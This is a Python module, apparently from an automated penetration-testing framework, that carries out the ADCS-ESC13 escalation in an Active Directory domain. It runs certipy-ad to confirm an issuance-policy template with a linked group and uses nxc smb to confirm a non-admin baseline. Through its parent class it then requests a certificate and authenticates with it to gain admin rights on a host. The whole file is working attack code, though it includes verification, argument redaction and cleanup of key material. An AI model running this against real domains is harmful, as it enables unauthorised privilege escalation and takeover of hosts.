"""ADCS-ESC13: issuance-policy group link grants access through a certificate.

Preflight verifies the template's linked-group ESC13 marker. A baseline SMB
authentication must succeed without admin rights; the issued certificate's
ticket must then gain admin rights to the same host. Both observations are
required before reporting the policy-group escalation.
"""
from __future__ import annotations

import json
import re
import tempfile
from dataclasses import replace
from pathlib import Path

from .. import netresolve
from ..recommend import values
from ._adcs_request_common import ADCSRequestExecutor
from .adcs_esc1 import _RE_NXC_AUTH_OK, _RE_NXC_PWNED
from .base import StepRecord, redact_argv


_PRINCIPAL = re.compile(r"Using principal:\s*['\"]?([^'\"\s]+)", re.I)


class ADCSESC13Executor(ADCSRequestExecutor):
    technique = "ADCS-ESC13"
    # The linked-group right exists only in the issued ticket. The ticket is
    # destroyed during verified cleanup; its account's NT hash does not carry
    # that issuance-policy group. Do not offer it as a new autopwn identity.
    recovers_credentials = False
    retention_supported = True
    verified_recipe = True
    template_default = ""
    template_description = "Client-authentication template with issuance-policy linked group."
    recipe_ref = ("ADCS-ESC13: confirm linked group and baseline non-admin "
                  "access; request own ESC13 certificate -> PKINIT -> require new "
                  "ticket-backed admin access; destroy issued key material")

    def can_gain_identity(self, ctx):
        return bool(ctx.config.retain_access)

    def produced(self, ctx, finding, params, artifact):
        return list(artifact.get("_retained_credentials", ())) if artifact.get("complete") else []

    def param_specs(self, ctx, finding):
        def own_principal(value):
            expected = self._upn(ctx.config.username or "", ctx.config.domain)
            return (None if self._upn(value, ctx.config.domain).casefold()
                    == expected.casefold() else "must be the authenticating principal")

        specs = super().param_specs(ctx, finding)
        return [replace(spec, recommended=ctx.config.username,
                        description="The account enrolling its own ESC13 certificate.",
                        validator=own_principal)
                if spec.name == "impersonate" else spec for spec in specs]

    def _requests(self, cfg, v):
        return [("cert_request", v["template"], [], cfg.username or "cert")]

    def _auth_binding_ok(self, output, cfg, v):
        match = _PRINCIPAL.search(output)
        expected = self._upn(cfg.username or "", cfg.domain)
        return bool(match and match.group(1).casefold() == expected.casefold())

    def _access_ok(self, result, output):
        return result.returncode == 0 and bool(_RE_NXC_PWNED.search(output))

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"certipy-ad find -oids -json (require {v['template']} ESC13 linked-group marker)",
            f"nxc smb {v['target_host']} with operator credential (require authenticated, non-admin)",
        ] + super().steps_preview(ctx, finding, params)

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)
        steps = []
        find_argv = ["certipy-ad", "find", *self._op_auth_argv(cfg),
                     "-dc-ip", cfg.dc_ip, "-target", cfg.dc_ip,
                     "-oids", "-json", "-output", "esc13-preflight"]
        if v.get("ldap_scheme"):
            find_argv += ["-ldap-scheme", v["ldap_scheme"]]
        with tempfile.TemporaryDirectory(prefix="adcs-esc13-") as folder:
            found = ctx.runner.run(find_argv, timeout=cfg.tool_timeout_s, cwd=folder)
            try:
                data = json.loads((Path(folder) / "esc13-preflight_Certipy.json").read_text())
                templates = data["Certificate Templates"].values()
                linked = any(
                    isinstance(t, dict)
                    and t.get("Template Name", "").casefold() == v["template"].casefold()
                    and "ESC13" in t.get("[!] Vulnerabilities", {})
                    and bool(t.get("Linked Groups"))
                    for t in templates)
            except (OSError, KeyError, TypeError, ValueError):
                linked = False
        steps.append(StepRecord("esc13_policy_preflight", linked,
                                redact_argv(find_argv), found.returncode))
        if not linked:
            return self._preflight_failure(steps, "esc13_policy_link_unconfirmed")

        baseline_argv = ["nxc", "smb", v["target_host"], "-d", netresolve.netbios(cfg),
                         *netresolve.nxc_auth_flags(cfg)]
        baseline = ctx.runner.run(baseline_argv, timeout=cfg.tool_timeout_s)
        baseline_out = baseline.stdout or ""
        non_admin = (baseline.returncode == 0
                     and bool(_RE_NXC_AUTH_OK.search(baseline_out))
                     and not _RE_NXC_PWNED.search(baseline_out))
        steps.append(StepRecord("baseline_non_admin", non_admin,
                                redact_argv(baseline_argv), baseline.returncode))
        if not non_admin:
            return self._preflight_failure(steps, "baseline_non_admin_unconfirmed")

        artifact = super().execute(ctx, finding, params)
        artifact["steps"][:0] = [s.as_step() for s in steps]
        return artifact

    def _preflight_failure(self, steps, error):
        return self._artifact(
            steps, {"classifier": "not_required", "op": None},
            {"applied": False, "rollback": {"performed": False,
                                           "method": None, "verified": False}},
            None, False, [error])
